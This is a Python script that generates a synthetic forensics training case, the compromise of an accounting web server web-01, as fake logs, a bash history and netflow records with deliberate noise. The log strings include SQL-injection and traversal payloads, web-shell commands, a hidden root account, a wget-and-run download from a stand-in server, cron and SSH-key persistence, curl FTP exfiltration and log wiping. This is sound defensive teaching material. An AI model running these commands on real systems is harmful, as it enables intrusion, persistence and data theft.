"""Генератор СИНТЕТИЧЕСКОГО демо-кейса для Режима 1 (Digital Forensics).

Сценарий: «Компрометация веб-сервера бухгалтерии web-01 (10.10.1.15)», ночь на 28.11.2026.
Внешние адреса взяты из документационных диапазонов RFC 5737 (203.0.113.0/24, 198.51.100.0/24),
поэтому совпадение с реальными узлами исключено. Все учётные записи и данные вымышлены.

В набор специально подмешан «шум», который агент обязан отсеять на фазе самопроверки:
  * поисковый робот Googlebot с массой 404;
  * плановое сканирование внутренним сканером уязвимостей (10.10.0.50);
  * мониторинг Zabbix (10.10.0.5), периодически открывающий SSH-соединения;
  * опечатка администратора ivanov при входе с рабочей станции;
  * ночной бэкап 3 ГБ на внутренний сервер резервного копирования;
  * единичные попытки подбора с 198.51.100.23 (фоновый интернет-шум).
"""
from __future__ import annotations

import csv
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUT = Path(__file__).resolve().parents[1] / "demo_data" / "forensics_webserver"
rnd = random.Random(20261128)
UTC = timezone.utc
D = datetime(2026, 11, 28, tzinfo=UTC)
HOST = "web-01"
SRV_IP = "10.10.1.15"
ATT = "203.0.113.45"       # атакующий (подбор + веб-атака)
C2 = "203.0.113.99"        # сервер управления / раздачи
EXF = "198.51.100.77"      # приёмник утечки (FTP)
NOISE_BF = "198.51.100.23"


def syslog_ts(dt: datetime) -> str:
    return dt.strftime("%b %d %H:%M:%S").replace(" 0", "  ", 1) if dt.day < 10 else dt.strftime("%b %d %H:%M:%S")


def t(h, m, s=0, day=D):
    return day.replace(hour=h, minute=m, second=s)


def gen_auth() -> list[tuple[datetime, str]]:
    lines: list[tuple[datetime, str]] = []
    pid = 30000

    def add(dt, proc, msg):
        nonlocal pid
        pid += rnd.randint(1, 9)
        lines.append((dt, f"{syslog_ts(dt)} {HOST} {proc}[{pid}]: {msg}"))

    # Zabbix: проверка доступности SSH каждые 5 минут (шум)
    dt = t(0, 0, 7)
    while dt < t(9, 30):
        add(dt, "sshd", f"Connection closed by 10.10.0.5 port {rnd.randint(40000, 60000)} [preauth]")
        dt += timedelta(minutes=5)
    # Фоновый интернет-шум: 3 попытки
    for i, u in enumerate(["admin", "ubnt", "pi"]):
        add(t(0, 41, 10 + i * 7), "sshd", f"Failed password for invalid user {u} from {NOISE_BF} port {rnd.randint(30000, 60000)} ssh2")
    # Подбор пароля атакующим 02:10–02:31
    users = ["admin", "root", "test", "oracle", "postgres", "ubuntu", "user", "backup", "ftp", "git"]
    dt = t(2, 10, 3)
    for i in range(64):
        u = users[i % len(users)]
        invalid = "" if u in ("root", "backup", "postgres") else "invalid user "
        add(dt, "sshd", f"Failed password for {invalid}{u} from {ATT} port {rnd.randint(30000, 60000)} ssh2")
        dt += timedelta(seconds=rnd.randint(14, 24))
    add(t(2, 31, 12), "sshd", f"Accepted password for backup from {ATT} port 51544 ssh2")
    add(t(2, 31, 12), "sshd", "pam_unix(sshd:session): session opened for user backup(uid=1003) by (uid=0)")
    add(t(2, 33, 40), "sudo", "  backup : TTY=pts/0 ; PWD=/home/backup ; USER=root ; COMMAND=/bin/bash")
    add(t(2, 36, 2), "useradd", "new user: name=sysupdate, UID=0, GID=0, home=/var/lib/sysupdate, shell=/bin/bash, from=/dev/pts/0")
    add(t(2, 36, 15), "passwd", "pam_unix(passwd:chauthtok): password changed for sysupdate")
    add(t(3, 5, 50), "sshd", "pam_unix(sshd:session): session closed for user backup")
    # Легитимная работа администратора (опечатка)
    add(t(8, 55, 31), "sshd", "Failed password for ivanov from 10.10.5.21 port 52114 ssh2")
    add(t(8, 55, 40), "sshd", "Accepted password for ivanov from 10.10.5.21 port 52114 ssh2")
    add(t(8, 55, 40), "sshd", "pam_unix(sshd:session): session opened for user ivanov(uid=1001) by (uid=0)")
    add(t(8, 57, 2), "sudo", "  ivanov : TTY=pts/1 ; PWD=/home/ivanov ; USER=root ; COMMAND=/usr/bin/systemctl status nginx")
    return lines


def gen_access() -> list[tuple[datetime, str]]:
    lines = []

    def add(dt, ip, method, path, status, size, ua, ref="-"):
        ts = dt.strftime("%d/%b/%Y:%H:%M:%S +0000")
        lines.append((dt, f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"'))

    norm_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
    # Обычные пользователи днём / вечером
    for i in range(40):
        dt = t(0, 0) + timedelta(minutes=rnd.randint(0, 9 * 60))
        ip = f"10.10.5.{rnd.randint(20, 60)}"
        add(dt, ip, "GET", rnd.choice(["/", "/login", "/reports/monthly", "/static/app.js", "/api/invoices?page=2"]), 200, rnd.randint(500, 40000), norm_ua)
    # Health-check
    dt = t(0, 0, 30)
    while dt < t(9, 30):
        add(dt, "10.10.0.5", "GET", "/health", 200, 2, "Zabbix")
        dt += timedelta(minutes=10)
    # Googlebot с массой 404 (шум)
    gb_ua = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
    for i in range(34):
        dt = t(0, 12) + timedelta(seconds=i * 37)
        path = rnd.choice(["/old/price.html", "/news/2019/", "/catalog?id=", "/sitemap_old.xml", "/files/report.pdf"]) + str(i)
        add(dt, "66.249.66.1", "GET", path, 404, 162, gb_ua)
    # Плановое сканирование внутренним сканером (шум) — 00:20, плановое окно ИТ
    ns_ua = "Mozilla/5.0 (compatible; Nessus SOAP)"
    for i, p in enumerate(["/admin/", "/phpmyadmin/", "/.git/config", "/wp-login.php", "/server-status", "/cgi-bin/test.cgi",
                           "/../../../../etc/passwd", "/backup.zip", "/.env", "/console/"] * 3):
        add(t(0, 20) + timedelta(seconds=i * 4), "10.10.0.50", "GET", p, 404, 162, ns_ua)
    # Атака 203.0.113.45: разведка sqlmap, SQLi, загрузка веб-шелла
    sq_ua = "sqlmap/1.8.4#stable (https://sqlmap.org)"
    probes = ["/api/invoices?id=1'", "/api/invoices?id=1%27%20OR%20%271%27=%271",
              "/api/invoices?id=1%20UNION%20SELECT%20NULL,username,password%20FROM%20users--",
              "/api/invoices?id=1;SELECT%20pg_sleep(5)--", "/download?file=../../../../etc/passwd",
              "/download?file=..%2f..%2f..%2fvar%2fwww%2f.env"]
    dt = t(1, 52, 10)
    for i in range(18):
        add(dt, ATT, "GET", probes[i % len(probes)], rnd.choice([500, 200, 403]), rnd.randint(100, 4000), sq_ua)
        dt += timedelta(seconds=rnd.randint(3, 9))
    add(t(2, 4, 41), ATT, "GET", "/upload", 200, 3120, norm_ua)
    add(t(2, 5, 3), ATT, "POST", "/upload.php", 200, 88, norm_ua, ref="http://web-01/upload")
    shell = "/uploads/img_4471.php"
    for k, (mm, ss, cmd) in enumerate([(6, 10, "id"), (6, 33, "whoami"), (7, 2, "cat+/etc/passwd"),
                                       (8, 15, "uname+-a"), (9, 40, "ls+-la+/home/backup"), (11, 5, "cat+/home/backup/.pgpass")]):
        add(t(2, mm, ss), ATT, "GET", f"{shell}?cmd={cmd}", 200, rnd.randint(40, 2000), norm_ua)
    return lines


def gen_syslog() -> list[tuple[datetime, str]]:
    lines = []
    pid = 2000

    def add(dt, proc, msg):
        nonlocal pid
        pid += rnd.randint(1, 40)
        lines.append((dt, f"{syslog_ts(dt)} {HOST} {proc}[{pid}]: {msg}"))

    for h in range(0, 10):
        add(t(h, 17), "CRON", "(root) CMD (cd / && run-parts --report /etc/cron.hourly)")
    add(t(0, 0, 1), "systemd", "Starting Daily rotation of log files...")
    add(t(0, 0, 2), "logrotate", "logrotate: ALERT exited abnormally with [0]")
    add(t(1, 0, 0), "CRON", "(root) CMD (/usr/local/bin/nightly_backup.sh)")
    dt = t(2, 50)
    while dt < t(9, 30):
        add(dt, "CRON", "(root) CMD (/tmp/.x.sh >/dev/null 2>&1)")
        dt += timedelta(minutes=10)
    return lines


def gen_bash() -> list[str]:
    cmds = [
        (t(2, 34, 1), "id"),
        (t(2, 34, 20), "cat /etc/shadow"),
        (t(2, 35, 10), "useradd -o -u 0 -g 0 -M -d /var/lib/sysupdate -s /bin/bash sysupdate"),
        (t(2, 36, 10), "passwd sysupdate"),
        (t(2, 38, 0), f"wget http://{C2}/x.sh -O /tmp/.x.sh"),
        (t(2, 38, 9), "chmod +x /tmp/.x.sh"),
        (t(2, 38, 15), "/tmp/.x.sh"),
        (t(2, 40, 2), '(crontab -l; echo "*/10 * * * * /tmp/.x.sh >/dev/null 2>&1") | crontab -'),
        (t(2, 41, 30), "mkdir -p /root/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeSyntheticKeyForDemoOnly0000000000 op@kali' >> /root/.ssh/authorized_keys"),
        (t(2, 44, 0), "pg_dump -U postgres accounting > /tmp/.cache/acc.sql"),
        (t(2, 47, 30), "tar czf /tmp/.cache/db_backup.tgz /tmp/.cache/acc.sql /srv/accounting/contracts"),
        (t(2, 52, 3), f"curl -T /tmp/.cache/db_backup.tgz ftp://{EXF}/in/ --user drop:drop2026"),
        (t(3, 1, 40), "shred -u /tmp/.cache/acc.sql /tmp/.cache/db_backup.tgz"),
        (t(3, 2, 10), "sed -i '/203.0.113.45/d' /var/log/nginx/access.log.1"),
        (t(3, 3, 0), "unset HISTFILE; history -c"),
    ]
    out = []
    for dt, c in cmds:
        out.append(f"#{int(dt.timestamp())}")
        out.append(c)
    return out


def gen_netflow() -> list[dict]:
    rows = []

    def add(dt, src, sp, dst, dp, proto, bout, bin_, action="ALLOW"):
        rows.append({"timestamp": dt.strftime("%Y-%m-%dT%H:%M:%SZ"), "src_ip": src, "src_port": sp, "dst_ip": dst,
                     "dst_port": dp, "proto": proto, "bytes_out": bout, "bytes_in": bin_, "action": action})

    # Ночной бэкап на внутренний сервер (две ночи подряд) — шум
    for day in (D - timedelta(days=1), D):
        add(day.replace(hour=1, minute=0, second=4), SRV_IP, 41522, "10.10.2.10", 873, "tcp", 3_180_000_000 + rnd.randint(0, 9_000_000), 1_200_000)
    # Обновления ОС
    add(t(0, 30, 2), SRV_IP, 50112, "91.189.91.81", 80, "tcp", 18_000, 42_000_000)
    # Обычные ответы клиентам
    for i in range(10):
        add(t(0, 0) + timedelta(minutes=rnd.randint(0, 540)), SRV_IP, 443, f"10.10.5.{rnd.randint(20, 60)}", rnd.randint(40000, 60000), "tcp", rnd.randint(20_000, 900_000), rnd.randint(1000, 9000))
    # Загрузка инструмента с C2
    add(t(2, 38, 1), SRV_IP, 50891, C2, 80, "tcp", 410, 48_213)
    # Маячок C2 каждые 10 минут (джиттер ±4 c)
    dt = t(2, 50, 2)
    while dt < t(9, 30):
        add(dt + timedelta(seconds=rnd.randint(-4, 4)), SRV_IP, rnd.randint(50000, 60000), C2, 443, "tcp", rnd.randint(300, 420), rnd.randint(150, 260))
        dt += timedelta(minutes=10)
    # Утечка на FTP
    add(t(2, 52, 4), SRV_IP, 51002, EXF, 21, "tcp", 1_320, 900)
    add(t(2, 52, 6), SRV_IP, 51003, EXF, 20, "tcp", 2_413_118_442, 31_800)
    rows.sort(key=lambda r: r["timestamp"])
    return rows


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    for name, lines in [("auth.log", gen_auth()), ("access.log", gen_access()), ("syslog", gen_syslog())]:
        lines.sort(key=lambda x: x[0])
        (OUT / name).write_text("\n".join(l for _, l in lines) + "\n", encoding="utf-8")
    (OUT / "root_bash_history.txt").write_text("\n".join(gen_bash()) + "\n", encoding="utf-8")
    rows = gen_netflow()
    with (OUT / "firewall_netflow.csv").open("w", newline="", encoding="utf-8") as fh:
        w = csv.DictWriter(fh, fieldnames=list(rows[0].keys()))
        w.writeheader()
        w.writerows(rows)
    meta = {
        "title": "Компрометация веб-сервера бухгалтерии web-01",
        "description": "Синтетический кейс: ночью 28.11.2026 на сервере web-01 (10.10.1.15) обнаружен подозрительный исходящий трафик. "
                       "Предоставлены выгрузки auth.log, access.log (nginx), syslog, bash_history root и netflow межсетевого экрана.",
        "host": HOST, "host_ip": SRV_IP, "synthetic": True,
        **{"tagline": "SQLi и веб-шелл → подбор SSH → скрытый root → C2 → утечка по FTP", "difficulty": "базовый", "tags": ["Linux", "веб", "SSH", "утечка"], "noise": ["Googlebot", "Nessus", "Zabbix", "ночной бэкап", "опечатка администратора", "фоновые попытки входа"]},
    }
    (OUT / "case.json").write_text(json.dumps(meta, ensure_ascii=False, indent=2), encoding="utf-8")
    print("written to", OUT)


if __name__ == "__main__":
    main()
